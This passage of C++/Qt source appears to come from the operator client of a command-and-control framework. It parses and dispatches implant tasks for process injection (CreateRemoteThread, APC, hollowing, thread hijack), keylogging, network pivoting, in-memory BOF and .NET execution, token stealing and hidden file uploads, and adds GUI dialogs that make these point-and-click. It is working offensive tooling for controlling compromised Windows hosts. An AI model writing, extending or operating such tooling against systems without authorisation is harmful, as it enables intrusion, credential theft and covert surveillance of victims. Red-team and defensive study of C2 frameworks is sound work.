        args.insert(QStringLiteral("format"), QStringLiteral("jpeg"));
        args.insert(QStringLiteral("quality"), 75);
    } else if (cmd == QLatin1String("sleep")) {
        const QStringList tokens = tokenizeArgs(rest);
        bool ok = false;
        const qint64 seconds = tokens.isEmpty() ? 0 : tokens.first().toLongLong(&ok);
        if (tokens.isEmpty() || !ok || seconds <= 0) {
            say(QStringLiteral("usage: sleep <seconds> [jitter%]"));
            return;
        }
        qint64 jitter = 20;
        if (tokens.size() > 1) {
            jitter = tokens.at(1).toLongLong(&ok);
            if (!ok) {
                say(QStringLiteral("jitter must be a number (0-100)"));
                return;
            }
        }
        type = QStringLiteral("sleep");
        args.insert(QStringLiteral("seconds"), seconds);
        args.insert(QStringLiteral("jitter"), jitter);
    } else if (cmd == QLatin1String("kill")) {
        type = QStringLiteral("kill");
    } else if (cmd == QLatin1String("killproc")) {
        const QStringList tokens = tokenizeArgs(rest);
        bool ok = false;
        const qint64 pid = tokens.isEmpty() ? 0 : tokens.first().toLongLong(&ok);
        if (tokens.size() != 1 || !ok || pid <= 0) {
            say(QStringLiteral("usage: killproc <pid>"));
            return;
        }
        // Dedicated task type: the implant force-terminates the pid via
        // the WinAPI (OpenProcess + TerminateProcess) — no shell detour.
        type = QStringLiteral("killproc");
        args.insert(QStringLiteral("pid"), pid);
    } else if (cmd == QLatin1String("inject")) {
        const QStringList tokens = tokenizeArgs(rest);
        bool ok = false;
        if (tokens.size() != 3) {
            say(QStringLiteral("usage: inject <method> <pid> <payload_id|file>"));
            return;
        }
        // Methods the server accepts for inject tasks (mirrors
        // INJECT_METHODS in models.cr).
        static const QStringList kInjectMethods = {
            QStringLiteral("createremotethread"),
            QStringLiteral("apc"),
            QStringLiteral("processhollowing"),
            QStringLiteral("threadhijack"),
        };
        const QString method = tokens.at(0).toLower();
        if (!kInjectMethods.contains(method)) {
            say(QStringLiteral("unknown inject method '%1' (available: %2)")
                    .arg(method, kInjectMethods.join(QStringLiteral(", "))));
            return;
        }
        const qint64 pid = tokens.at(1).toLongLong(&ok);
        if (!ok || pid <= 0) {
            say(QStringLiteral("pid must be a positive integer"));
            return;
        }
        const QString source = tokens.at(2);
        type = QStringLiteral("inject");
        args.insert(QStringLiteral("method"), method);
        args.insert(QStringLiteral("pid"), pid);
        bool numeric = !source.isEmpty();
        for (const QChar ch : source) {
            numeric = numeric && ch.isDigit();
        }
        QString sourceDesc;
        if (numeric) {
            // Numeric token: a payload id (the server reads that
            // payload's built 'bin' artifact at dispatch time).
            const qint64 payloadId = source.toLongLong();
            args.insert(QStringLiteral("payload_id"), payloadId);
            sourceDesc = QStringLiteral("payload %1").arg(payloadId);
        } else {
            // Otherwise a local blob file, shipped like `upload`.
            QFile local(source);
            if (!local.open(QIODevice::ReadOnly)) {
                say(QStringLiteral("could not read %1").arg(source));
                return;
            }
            const QByteArray raw = local.readAll();
            local.close();
            args.insert(QStringLiteral("data_b64"),
                        QString::fromLatin1(raw.toBase64()));
            sourceDesc = QStringLiteral("file %1").arg(source);
        }
        // Explicit dispatch confirmation so the method, the target and
        // the blob's origin are visible before the result lands (the
        // task's own output arrives in this same log later).
        say(QStringLiteral("inject: %1 -> PID %2 (%3)")
                .arg(method, QString::number(pid), sourceDesc));
    } else if (cmd == QLatin1String("keylog")) {
        const QStringList tokens = tokenizeArgs(rest);
        if (tokens.isEmpty()) {
            say(QStringLiteral("usage: keylog start|stop|flush [interval]"));
            return;
        }
        const QString action = tokens.first().toLower();
        if (action != QLatin1String("start") &&
            action != QLatin1String("stop") &&
            action != QLatin1String("flush")) {
            say(QStringLiteral("usage: keylog start|stop|flush [interval]"));
            return;
        }
        // Dedicated task type (implant/src/keylog.c): start begins
        // capture (optional auto-flush interval in seconds), flush
        // reports the delta since the last report, stop tears the
        // capture down and reports the FULL buffer. Auto-flush deltas
        // keep riding the start task's result stream once it is done.
        type = QStringLiteral("keylog");
        args.insert(QStringLiteral("action"), action);
        if (action == QLatin1String("start") && tokens.size() > 1) {
            bool ok = false;
            const qint64 interval = tokens.at(1).toLongLong(&ok);
            if (tokens.size() > 2 || !ok || interval <= 0) {
                say(QStringLiteral("usage: keylog start [interval] — "
                                   "interval: auto-flush seconds "
                                   "(omit: flush/stop only)"));
                return;
            }
            args.insert(QStringLiteral("interval"), interval);
        }
    } else if (cmd == QLatin1String("pivot")) {
        const QStringList tokens = tokenizeArgs(rest);
        if (tokens.isEmpty() || tokens.size() > 2) {
            say(QStringLiteral("usage: pivot <port> [bind]"));
            return;
        }
        bool ok = false;
        const qint64 port = tokens.first().toLongLong(&ok);
        if (!ok || port < 1 || port > 65535) {
            say(QStringLiteral("usage: pivot <port> [bind] — port: 1-65535"));
            return;
        }
        // Dedicated task type (implant/src/pivot.c): starts the relay
        // listener on the port. The server maps port->TK_PID and
        // bind->TK_PATH (docs/protocol.md "Pivoting"); a bad bind
        // charset 400s at creation like every other typed task.
        type = QStringLiteral("pivot");
        args.insert(QStringLiteral("port"), port);
        if (tokens.size() > 1) {
            args.insert(QStringLiteral("bind"), tokens.at(1));
        }
    } else if (cmd == QLatin1String("bof")) {
        const QStringList tokens = tokenizeArgs(rest);
        if (tokens.isEmpty()) {
            // Bare "bof": fall back to the BOFs tab's selected row, so the
            // operator can run what they are looking at without retyping.
            const QJsonObject selected = selectedArtifactRecord(m_bofsTable);
            if (selected.isEmpty()) {
                say(QStringLiteral("usage: bof <name-or-id> [args...] — args may "
                                   "carry i:/s:/Z:/b:/z: type prefixes; or select "
                                   "an object in the BOFs tab"));
                return;
            }
            // Recursive parse of the explicit numeric form (the caller
            // echoes the typed line; no second echo here — and a
            // timeloop inner command resolves the same way).
            parseCommand(QStringLiteral("bof %1")
                             .arg(QString::number(selected.value(QStringLiteral("id"))
                                                      .toDouble(),
                                                  'f', 0)),
                         agentId, type, args);
            return;
        }
        // Resolve <name-or-id> to a stored bof id. Numeric tokens are ids
        // (the server re-checks the row at creation); anything else is a
        // name looked up in the cached list — a miss asks for a refresh so
        // a just-uploaded object resolves on the second try.
        const QString source = tokens.first();
        bool ok = false;
        const qint64 bofId = source.toLongLong(&ok);
        qint64 resolvedId = ok && bofId > 0 ? bofId : 0;
        QString resolvedName;
        if (resolvedId == 0) {
            for (const QJsonValue &value : m_bofs) {
                const QJsonObject bof = value.toObject();
                if (bof.value(QStringLiteral("name")).toString() != source) {
                    continue;
                }
                resolvedId = static_cast<qint64>(
                    bof.value(QStringLiteral("id")).toDouble());
                resolvedName = source;
                break;
            }
        }
        if (resolvedId == 0) {
            refreshBofs();
            say(QStringLiteral("unknown bof '%1' — upload it in the BOFs tab "
                               "(the list refreshed; try again)")
                    .arg(source));
            return;
        }
        // The object itself is resolved server-side at dispatch (the bofs
        // table's bytes ride TK_DATA, the inject precedent); argv rides
        // the args list. A token may carry a bof_pack type prefix -
        // i:/s:/Z:/b:/z: - selecting the datap-blob field layout the
        // implant packs for that argument (bare tokens are string
        // fields; "--" escapes a value that itself starts with a
        // prefix). The collected schema rides the task's "format" arg
        // (TK_PATH at dispatch, the dotnet-mode precedent); it is
        // omitted entirely when every token was bare, so the string-only
        // wire shape is unchanged.
        type = QStringLiteral("bof");
        args.insert(QStringLiteral("bof_id"), resolvedId);
        if (tokens.size() > 1) {
            QJsonArray argList;
            QString format;
            bool typed = false;
            for (int i = 1; i < tokens.size(); ++i) {
                QString token = tokens.at(i);
                QChar field; // null = bare (string field)
                if (token.startsWith(QLatin1String("--"))) {
                    token = token.mid(2); // escape: force a string field
                } else if (token.size() >= 2 &&
                           token.at(1) == QLatin1Char(':')) {
                    const QChar c = token.at(0);
                    if (c == QLatin1Char('z') || c == QLatin1Char('Z') ||
                        c == QLatin1Char('i') || c == QLatin1Char('s') ||
                        c == QLatin1Char('b')) {
                        field = c;
                        token = token.mid(2);
                        typed = true;
                    }
                }
                argList.append(token);
                format.append(field.isNull() ? QLatin1Char('z') : field);
            }
            args.insert(QStringLiteral("args"), argList);
            if (typed) {
                args.insert(QStringLiteral("format"), format);
            }
        }
        say(QStringLiteral("bof: %1 (%2)")
                .arg(resolvedName.isEmpty() ? QString::number(resolvedId) : resolvedName,
                     QString::number(resolvedId)));
    } else if (cmd == QLatin1String("dotnet")) {
        const QStringList tokens = tokenizeArgs(rest);
        // The mode is ALWAYS explicit (no silent fallback - the executors
        // are completely different: in-process CLR hosting vs a spawned
        // process), so a bare `dotnet <name>` or a missing/bad mode shows
        // the usage instead of guessing.
        if (tokens.isEmpty() ||
            (tokens.first() != QLatin1String("inline") &&
             tokens.first() != QLatin1String("subproc"))) {
            say(QStringLiteral("usage: dotnet inline|subproc <name[@version]-or-id> [args...]"));
            return;
        }
        const QString mode = tokens.first();
        if (tokens.size() < 2) {
            say(QStringLiteral("usage: dotnet inline|subproc <name[@version]-or-id> [args...] — "
                               "or select a file in the Dotnet tab"));
            return;
        }
        // Resolve <name[@version]-or-id> to a stored dotnet id. Numeric
        // tokens are ids (the server re-checks the row at creation);
        // anything else is a cached name, optionally qualified with its
        // .NET version when the same tool is stored for several runtimes.
        // A bare name still matches the first cached row; a miss asks for a
        // refresh so a just-uploaded file resolves on the second try.
        const QString source = tokens.at(1);
        bool ok = false;
        const qint64 dotnetId = source.toLongLong(&ok);
        qint64 resolvedId = ok && dotnetId > 0 ? dotnetId : 0;
        QString resolvedName;
        const int separator = source.lastIndexOf(QLatin1Char('@'));
        const QString sourceName = separator < 0 ? source : source.left(separator);
        const QString sourceVersion = separator < 0 ? QString() : source.mid(separator + 1);
        if (resolvedId == 0) {
            for (const QJsonValue &value : m_dotnets) {
                const QJsonObject dotnet = value.toObject();
                if (dotnet.value(QStringLiteral("name")).toString() != sourceName) {
                    continue;
                }
                const QString version =
                    dotnet.value(QStringLiteral("dotnet_version")).toString();
                if (!sourceVersion.isEmpty() && version != sourceVersion) {
                    continue;
                }
                resolvedId = static_cast<qint64>(
                    dotnet.value(QStringLiteral("id")).toDouble());
                resolvedName = separator < 0
                                   ? source
                                   : sourceName + QLatin1Char('@') + sourceVersion;
                break;
            }
        }
        if (resolvedId == 0) {
            refreshDotnets();
            say(QStringLiteral("unknown dotnet '%1' — upload it in the Dotnet "
                               "tab (the list refreshed; try again)")
                    .arg(source));
            return;
        }
        // The file itself is resolved server-side at dispatch (the
        // dotnets table's bytes ride TK_DATA, the bof precedent); the
        // mode rides TK_PATH and argv the args list.
        type = QStringLiteral("dotnet");
        args.insert(QStringLiteral("mode"), mode);
        args.insert(QStringLiteral("dotnet_id"), resolvedId);
        if (tokens.size() > 2) {
            QJsonArray argList;
            for (int i = 2; i < tokens.size(); ++i) {
                argList.append(tokens.at(i));
            }
            args.insert(QStringLiteral("args"), argList);
        }
        say(QStringLiteral("dotnet %1: %2 (%3)")
                .arg(mode,
                     resolvedName.isEmpty() ? QString::number(resolvedId) : resolvedName,
                     QString::number(resolvedId)));
    } else {
        say(
            QStringLiteral("unknown command: %1 — type 'help' for the list").arg(cmd));
    }
}

// The `timeloop` wrapper (docs/protocol.md "TimeLoop"): subcommands plus
// the "<count> <interval_sec> <command...>" form. The loop itself is
// server-side (the loops table + the scheduler fiber); the client only
// creates, lists and stops. The inner command rides the shared parser, so
// every task type works as a loop body.
void MainWindow::runTimeloop(const QString &rest, const QString &agentId)
{
    auto say = [this, agentId](const QString &text) {
        if (agentId.isEmpty()) {
            appendConsole(text);
        } else {
            appendAgentLog(agentId, text);
        }
    };

    const QStringList tokens = tokenizeArgs(rest);
    if (tokens.isEmpty()) {
        say(QStringLiteral("usage: timeloop <count> <interval_sec> <command...> "
                          "| timeloop list | timeloop stop <id>"));
        return;
    }

    const QString sub = tokens.first().toLower();
    if (sub == QLatin1String("list")) {
        m_api.listLoops(agentId);
        return;
    }
    if (sub == QLatin1String("stop")) {
        bool ok = false;
        const qint64 id = tokens.value(1).toLongLong(&ok);
        if (tokens.size() != 2 || !ok || id <= 0) {
            say(QStringLiteral("usage: timeloop stop <id>"));
            return;
        }
        m_api.deleteLoop(id); // confirmation lands via loopDeleted
        return;
    }

    // "<count> <interval_sec> <command...>". The server enforces the
    // bounds (count 1..10000, interval 0..604800); reject parse failures
    // and negatives here for a fast, local message.
    if (tokens.size() < 3) {
        say(QStringLiteral("usage: timeloop <count> <interval_sec> <command...>"));
        return;
    }
    bool countOk = false;
    bool intervalOk = false;
    const int count = tokens.at(0).toInt(&countOk);
    const int intervalSec = tokens.at(1).toInt(&intervalOk);
    if (!countOk || !intervalOk || count < 1 || intervalSec < 0) {
        say(QStringLiteral("timeloop: count and interval_sec must be integers, "
                          "count >= 1, interval_sec >= 0"));
        return;
    }

    // Rebuild the inner command from the RAW text: tokenizeArgs strips
    // quotes, and the inner command must keep them ('exec "C:\Program
    // Files\app.exe"'). The first two tokens are plain numbers, so a
    // whitespace scan skips them safely.
    int pos = 0;
    for (int token = 0; token < 2; ++token) {
        while (pos < rest.size() &&
               (rest.at(pos) == QLatin1Char(' ') ||
                rest.at(pos) == QLatin1Char('\t'))) {
            ++pos;
        }
        while (pos < rest.size() && rest.at(pos) != QLatin1Char(' ') &&
               rest.at(pos) != QLatin1Char('\t')) {
            ++pos;
        }
    }
    const QString inner = rest.mid(pos).trimmed();
    if (inner.isEmpty()) {
        say(QStringLiteral("timeloop: missing inner command"));
        return;
    }

    QString type;
    QJsonObject args;
    parseCommand(inner, agentId, type, args);
    if (type.isEmpty()) {
        return; // usage error already said into the log
    }

    // Register the dispatch like a direct command: the FIRST iteration's
    // task events match it and render beacon-style. Later iterations
    // carry the server's args.loop tag instead (matched by
    // loopIterationOf in the task_complete handler).
    ConsoleDispatch dispatch;
    dispatch.agentId = agentId;
    dispatch.type = type;
    dispatch.args = args;
    m_consoleDispatches.append(dispatch);
    while (m_consoleDispatches.size() > 64) {
        m_consoleDispatches.removeFirst();
    }
    m_api.createLoop(agentId, type, args, count, intervalSec);
}

// TimeLoop iteration tag (docs/protocol.md "TimeLoop"): server-created
// iteration tasks carry args.loop = {id, iteration, total}. *header* gets
// the "[loop 3/12] <type> <args>" console prefix; it may be null (a
// tag-presence check only). False for tasks without a usable tag.
bool MainWindow::loopIterationOf(const QJsonObject &task, QString *header)
{
    const QJsonObject args = task.value(QStringLiteral("args")).toObject();
    const QJsonValue tag = args.value(QStringLiteral("loop"));
    if (!tag.isObject()) {
        return false;
    }
    const QJsonObject tagObj = tag.toObject();
    const int total = tagObj.value(QStringLiteral("total")).toInt();
    if (total <= 0) {
        return false;
    }
    if (header) {
        const QString summary = taskArgsSummary(args);
        *header = QStringLiteral("[loop %1/%2] %3%4")
                      .arg(tagObj.value(QStringLiteral("iteration")).toInt())
                      .arg(total)
                      .arg(task.value(QStringLiteral("type")).toString())
                      .arg(summary.isEmpty() ? QString()
                                             : QLatin1Char(' ') + summary);
    }
    return true;
}

// One-line summary of a task's args for the [loop i/N] console header:
// the command/path/argv keys in command order first, then any other
// scalar arg. Bulky blobs (data_b64), boolean flags and the loop tag
// itself never ride.
QString MainWindow::taskArgsSummary(const QJsonObject &args)
{
    static const char *const kPrimary[] = {"command", "path", "args"};
    static const char *const kSkip[] = {"loop", "data_b64", "overwrite", "hidden"};

    QStringList parts;
    for (const char *key : kPrimary) {
        const QJsonValue value = args.value(QLatin1String(key));
        if (value.isString()) {
            const QString text = value.toString();
            if (!text.isEmpty()) {
                parts << text;
            }
        } else if (value.isArray()) {
            QStringList elements;
            for (const QJsonValue &element : value.toArray()) {
                elements << element.toString();
            }
            if (!elements.isEmpty()) {
                parts << elements.join(QLatin1Char(' '));
            }
        }
    }
    for (auto it = args.constBegin(); it != args.constEnd(); ++it) {
        const QString key = it.key();
        bool handled = false;
        for (const char *entry : kPrimary) {
            if (key == QLatin1String(entry)) {
                handled = true;
                break;
            }
        }
        for (const char *entry : kSkip) {
            if (key == QLatin1String(entry)) {
                handled = true;
                break;
            }
        }
        if (handled) {
            continue;
        }
        const QJsonValue &value = it.value();
        if (value.isString()) {
            parts << value.toString();
        } else if (value.isBool()) {
            if (value.toBool()) {
                parts << key; // flag-style arg (e.g. the upload --hidden)
            }
        } else if (value.isDouble()) {
            // Numeric args (pid, seconds, ids) ride as plain numbers.
            parts << QString::number(value.toDouble(), 'g', 12);
        }
    }
    return parts.join(QLatin1Char(' '));
}

// ------------------------------------------------- agents-table quick actions

namespace {

struct AgentQuickAction {
    const char *label;
    const char *tooltip;
    void (MainWindow::*fn)();
};

// Adding a quick action = adding a row here (plus the implementation).
const AgentQuickAction kAgentQuickActions[] = {
    {"View process tree",
     "Run `ps` on this implant and show the hierarchy in the "
     "Processes tab",
     &MainWindow::quickActionProcesses},
    {"Browse files",
     "Open the implant's filesystem in the Files tab: folder tree "
     "on the left, file list on the right (one folder per request, "
     "on demand)",
     &MainWindow::quickActionFiles},
    {"Capture screenshot",
     "Take a virtual-desktop screenshot; the capture lands in the "
     "Screenshots tab when it completes",
     &MainWindow::quickActionScreenshot},
    {"Adjust sleep...",
     "Change this implant's check-in interval and jitter",
     &MainWindow::quickActionSleep},
    {"Kill implant",
     "Send the kill task: the implant reports once more, then exits "
     "(the row stays until deleted)",
     &MainWindow::quickActionKill},
};

// Appends the shared per-agent quick actions to a menu. The agents-table
// right-click and the graph's node context menu offer the same set.
void appendAgentQuickActions(QMenu *menu, MainWindow *window)
{
    for (const AgentQuickAction &entry : kAgentQuickActions) {
        auto *action = menu->addAction(QString::fromUtf8(entry.label));
        action->setToolTip(QString::fromUtf8(entry.tooltip));
        QObject::connect(action, &QAction::triggered, window, entry.fn);
    }
}

} // namespace

void MainWindow::showAgentsMenu(const QPoint &pos)
{
    QTableWidgetItem *item = m_agentsTable->itemAt(pos);
    if (!item) {
        return;
    }
    // Cobalt Strike style: the menu always applies to the implant under
    // the cursor — select it first so every action targets the right row.
    m_agentsTable->setCurrentCell(item->row(), 0);

    QMenu menu(this);
    appendAgentQuickActions(&menu, this);
    menu.exec(m_agentsTable->viewport()->mapToGlobal(pos));
}

// Picks an agent's row in the agents table by id. The table's current row
// IS the app's selection: the command bar, console, bottom panels and the
// graph highlight all hang off it (onAgentRowChanged), so every surface
// that wants to select an implant funnels through here.
void MainWindow::selectAgentRow(const QString &agentId)
{
    if (agentId.isEmpty()) {
        return;
    }
    for (int r = 0; r < m_agentsTable->rowCount(); ++r) {
        QTableWidgetItem *item = m_agentsTable->item(r, 0);
        if (item && item->data(Qt::UserRole).toString() == agentId) {
            m_agentsTable->setCurrentCell(r, 0);
            return;
        }
    }
}

// A graph node click is a table selection — the command bar, console and
// bottom panels follow through the one selection path.
void MainWindow::onGraphAgentSelected(const QString &agentId)
{
    selectAgentRow(agentId);
}

// Double-click: select + put that implant's console on screen (the Console
// tab shows the SELECTED implant's log; re-dock it if it was closed).
void MainWindow::onGraphAgentOpen(const QString &agentId)
{
    selectAgentRow(agentId);
    if (m_consolePage) {
        showTab(m_consolePage);
    }
    m_commandEdit->setFocus();
}

// Right-click on a graph node: select it, then the shared quick actions
// plus the graph-only ones (open console, copy id).
void MainWindow::onGraphAgentMenu(const QString &agentId, const QPoint &globalPos)
{
    selectAgentRow(agentId);
    QMenu menu(this);
    auto *consoleAction = menu.addAction(QStringLiteral("Open console"));
    consoleAction->setToolTip(QStringLiteral(
        "Select this implant and show its log in the Console tab"));
    connect(consoleAction, &QAction::triggered, this,
            [this, agentId]() { onGraphAgentOpen(agentId); });
    auto *copyAction = menu.addAction(QStringLiteral("Copy id"));
    copyAction->setToolTip(QStringLiteral("Copy the agent id to the clipboard"));
    connect(copyAction, &QAction::triggered, this, [agentId]() {
        QApplication::clipboard()->setText(agentId);
    });
    menu.addSeparator();
    appendAgentQuickActions(&menu, this);
    menu.exec(globalPos);
}

void MainWindow::quickActionProcesses()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    // showTab re-docks the viewer if its tab was closed, then selects it.
    showTab(m_processTree);
    // The typed-command path: echoes "> ps", registers the dispatch so the
    // raw table renders beacon-style, and onWsEvent feeds the tree.
    runCommandLine(QStringLiteral("ps"));
}

void MainWindow::quickActionFiles()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    // showTab re-docks the browser if its tab was closed, then selects it.
    showTab(m_filesBrowser);
    // The cached tree swaps in; autoOpen lists the implant's session cwd
    // (enum_dir with no path) only when it was never listed, so browsing
    // again never wipes what the operator already looked at.
    m_filesBrowser->openAgent(m_selectedAgentId, m_selectedAgentName,
                              /*autoOpen=*/true);
}

void MainWindow::quickActionScreenshot()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    // showTab re-docks the gallery if its tab was closed, then selects it.
    showTab(m_screenshotsViewer);
    // The typed-command path: echoes "> screenshot", registers the
    // dispatch, and onWsEvent refetches the gallery when the capture
    // completes — so the new thumbnail appears live in this tab.
    runCommandLine(QStringLiteral("screenshot"));
}

void MainWindow::quickActionSleep()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("sleepDialog"));
    frameDialog(&dialog, QStringLiteral("Adjust sleep"));

    auto *form = new QFormLayout;
    auto *secondsSpin = new QSpinBox;
    secondsSpin->setObjectName(QStringLiteral("sleepSecondsSpin"));
    secondsSpin->setRange(1, 86400);
    secondsSpin->setSuffix(QStringLiteral(" s"));
    auto *jitterSpin = new QSpinBox;
    jitterSpin->setObjectName(QStringLiteral("sleepJitterSpin"));
    jitterSpin->setRange(0, 100);
    jitterSpin->setSuffix(QStringLiteral(" %"));
    // Prefill from the agent row's current values — the server persists
    // them when a sleep task completes.
    secondsSpin->setValue(
        qBound(1, m_selectedAgentJson.value(QStringLiteral("sleep")).toInt(60),
               86400));
    jitterSpin->setValue(
        qBound(0, m_selectedAgentJson.value(QStringLiteral("jitter")).toInt(0),
               100));
    form->addRow(QStringLiteral("Check-in interval"), secondsSpin);
    form->addRow(QStringLiteral("Jitter"), jitterSpin);

    // Standard box: OK is the default action, Cancel rejects. The
    // object names stay put — the demo harness in main.cpp clicks them
    // by name. The factory leaves accepted() wiring to the caller.
    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(
        QStringLiteral("sleepOkButton"));
    buttons->button(QDialogButtonBox::Cancel)->setObjectName(
        QStringLiteral("sleepCancelButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog,
            &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(buttons);

    if (dialog.exec() == QDialog::Accepted) {
        // Back through the typed-command path so the change is echoed and
        // the server's sleep-task persistence updates the agent row.
        runCommandLine(QStringLiteral("sleep %1 %2")
                           .arg(secondsSpin->value())
                           .arg(jitterSpin->value()));
    }
}

void MainWindow::quickActionKill()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    // The typed-command path: echoes "> kill", registers the dispatch so
    // the implant's final report renders beacon-style. The implant exits
    // after that check-in; the row goes stale until it is deleted.
    runCommandLine(QStringLiteral("kill"));
}

// The "Inject" submenu's dialog: target PID + which server payload to
// ship. The typed command `inject <method> <pid> <payload_id>` covers the
// same ground (including a local blob file instead of a payload id); the
// dialog just makes the common case point-and-click.
void MainWindow::quickActionInject(const QString &method, qint64 prefillPid)
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("injectDialog"));
    const QString target =
        m_selectedAgentName.isEmpty() ? m_selectedAgentId : m_selectedAgentName;
    frameDialog(&dialog, QStringLiteral("Inject into %1").arg(target));

    auto *form = new QFormLayout;
    auto *pidSpin = new QSpinBox;
    pidSpin->setObjectName(QStringLiteral("injectPidSpin"));
    pidSpin->setRange(1, 4194303); // the Windows PID space
    // Right-clicking a process row seeds the target; otherwise the
    // operator types it. setValue clamps into the spin's range.
    pidSpin->setValue(prefillPid > 0 ? prefillPid : 1000);
    form->addRow(QStringLiteral("Target PID"), pidSpin);

    auto *payloadCombo = new QComboBox;
    payloadCombo->setObjectName(QStringLiteral("injectPayloadCombo"));
    for (const QJsonValue &value : m_payloads) {
        const QJsonObject payload = value.toObject();
        const qint64 id =
            static_cast<qint64>(payload.value(QStringLiteral("id")).toDouble());
        payloadCombo->addItem(
            QStringLiteral("#%1  %2 (%3, %4)")
                .arg(id)
                .arg(payload.value(QStringLiteral("artifact")).toString())
                .arg(payload.value(QStringLiteral("arch")).toString())
                .arg(payload.value(QStringLiteral("status")).toString()),
            id);
    }
    if (payloadCombo->count() == 0) {
        // Nothing to ship: the server reads the payload's built 'bin'
        // artifact at dispatch time, so an empty list means "build one
        // first" rather than an error.
        payloadCombo->addItem(
            QStringLiteral("(no payloads — build one in the Payloads tab)"));
    } else {
        // Preselect the row highlighted in the Payloads tab, when any.
        const QJsonObject selected = selectedPayload();
        if (!selected.isEmpty()) {
            const qint64 selectedId =
                static_cast<qint64>(selected.value(QStringLiteral("id")).toDouble());
            for (int i = 0; i < payloadCombo->count(); ++i) {
                if (payloadCombo->itemData(i).toLongLong() == selectedId) {
                    payloadCombo->setCurrentIndex(i);
                    break;
                }
            }
        }
    }
    form->addRow(QStringLiteral("Payload"), payloadCombo);

    auto *hint = new QLabel(QStringLiteral(
        "The server ships the payload's built blob to the implant when the "
        "task dispatches."));
    hint->setWordWrap(true);
    hint->setStyleSheet(QStringLiteral("color: palette(midtext);"));

    // Standard box: OK is the default action, Cancel rejects. The
    // object names stay put — the demo harness clicks buttons by name.
    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(
        QStringLiteral("injectOkButton"));
    // The placeholder item carries no payload id: without a real payload
    // there is nothing to dispatch, so OK stays disabled.
    buttons->button(QDialogButtonBox::Ok)->setEnabled(!m_payloads.isEmpty());
    buttons->button(QDialogButtonBox::Cancel)->setObjectName(
        QStringLiteral("injectCancelButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog,
            &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(hint);
    root->addWidget(buttons);

    if (dialog.exec() == QDialog::Accepted) {
        const qint64 payloadId = payloadCombo->currentData().toLongLong();
        // Back through the typed-command path so the dispatch is echoed
        // and registered: the result renders beacon-style in this
        // implant's console, exactly like typing it.
        runCommandLine(QStringLiteral("inject %1 %2 %3")
                           .arg(method, QString::number(pidSpin->value()),
                                QString::number(payloadId)));
    }
}

void MainWindow::quickActionStealToken(qint64 pid)
{
    if (m_selectedAgentId.isEmpty() || pid <= 0) {
        return;
    }
    // Back through the typed-command path so the dispatch is echoed and
    // registered: the token task's output ("stolen <user> ... -> slot n")
    // renders beacon-style in this implant's console, exactly like typing
    // "token steal <pid>". The vaulted token then shows in `token list`.
    runCommandLine(QStringLiteral("token steal %1").arg(pid));
}

void MainWindow::quickActionKillProcess(qint64 pid)
{
    if (m_selectedAgentId.isEmpty() || pid <= 0) {
        return;
    }
    // Back through the typed-command path so the dispatch is echoed and
    // registered: the killproc task's output renders beacon-style in this
    // implant's console, exactly like typing "killproc <pid>".
    runCommandLine(QStringLiteral("killproc %1").arg(pid));
}

// The Files tab asked for a listing: an enum_dir task on the implant that
// owns the tree the request came from ("" = its session cwd). Not
// console-dispatched — the browser renders the result; the console only
// gets the summary line.
void MainWindow::onFetchDir(const QString &agentId, const QString &path)
{
    if (qEnvironmentVariableIsSet("HALITE_TRACE_FETCH")) {
        fprintf(stderr, "TRACE onFetchDir path='%s' agent=%s\n",
                path.toUtf8().constData(),
                agentId.toUtf8().constData());
    }
    if (agentId.isEmpty()) {
        return;
    }
    QJsonObject args;
    if (!path.isEmpty()) {
        args.insert(QStringLiteral("path"), path);
    }
    m_api.createTask(agentId, QStringLiteral("enum_dir"), args);
}

// The Files tab's "Upload…" action: a small dialog picks the local file
// (and optionally marks it hidden on the implant). The upload itself
// dispatches through the command bar, so it echoes and renders like a
// typed `upload` (including its beacon-style result).
void MainWindow::onFilesUpload(const QString &remoteDir)
{
    QDialog dialog(this);
    frameDialog(&dialog, QStringLiteral("Upload file"));
    auto *layout = new QVBoxLayout(&dialog);

    auto *pathRow = new QHBoxLayout;
    auto *pathEdit = new QLineEdit;
    pathEdit->setObjectName(QStringLiteral("filesUploadPathEdit"));
    pathEdit->setPlaceholderText(QStringLiteral("Local file to upload..."));
    auto *browseButton = new QPushButton(QStringLiteral("Browse..."));
    pathRow->addWidget(pathEdit, 1);
    pathRow->addWidget(browseButton);
    auto *hiddenBox = new QCheckBox(QStringLiteral("Make hidden"));
    hiddenBox->setObjectName(QStringLiteral("filesUploadHiddenBox"));
    auto *targetLabel = new QLabel;
    // "Goes to:" preview — the file keeps its own name inside the shown
    // folder (an empty remoteDir = the implant's session cwd).
    auto targetFor = [remoteDir](const QString &local) {
        const QString name = QFileInfo(local).fileName();
        if (name.isEmpty()) {
            return QString();
        }
        QString target = remoteDir;
        if (!target.isEmpty() && !target.endsWith(QLatin1Char('\\')) &&
            !target.endsWith(QLatin1Char('/'))) {
            target += QLatin1Char('\\');
        }
        return target + name;
    };
    auto updateTarget = [pathEdit, targetLabel, targetFor]() {
        const QString target = targetFor(pathEdit->text());
        targetLabel->setText(target.isEmpty()
                                 ? QStringLiteral("Goes to: (a file name is "
                                                  "required)")
                                 : QStringLiteral("Goes to: %1").arg(target));
    };
    connect(pathEdit, &QLineEdit::textChanged, this, updateTarget);
    connect(browseButton, &QPushButton::clicked, this, [this, pathEdit]() {
        const QString picked = QFileDialog::getOpenFileName(
            this, QStringLiteral("Choose file to upload"));
        if (!picked.isEmpty()) {
            pathEdit->setText(picked);
        }
    });
    // Standard box: OK is the default action (the hand-rolled box left
    // it without one, so Enter did not accept), Cancel rejects. The
    // object name stays put — the demo harness clicks it by name.
    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(
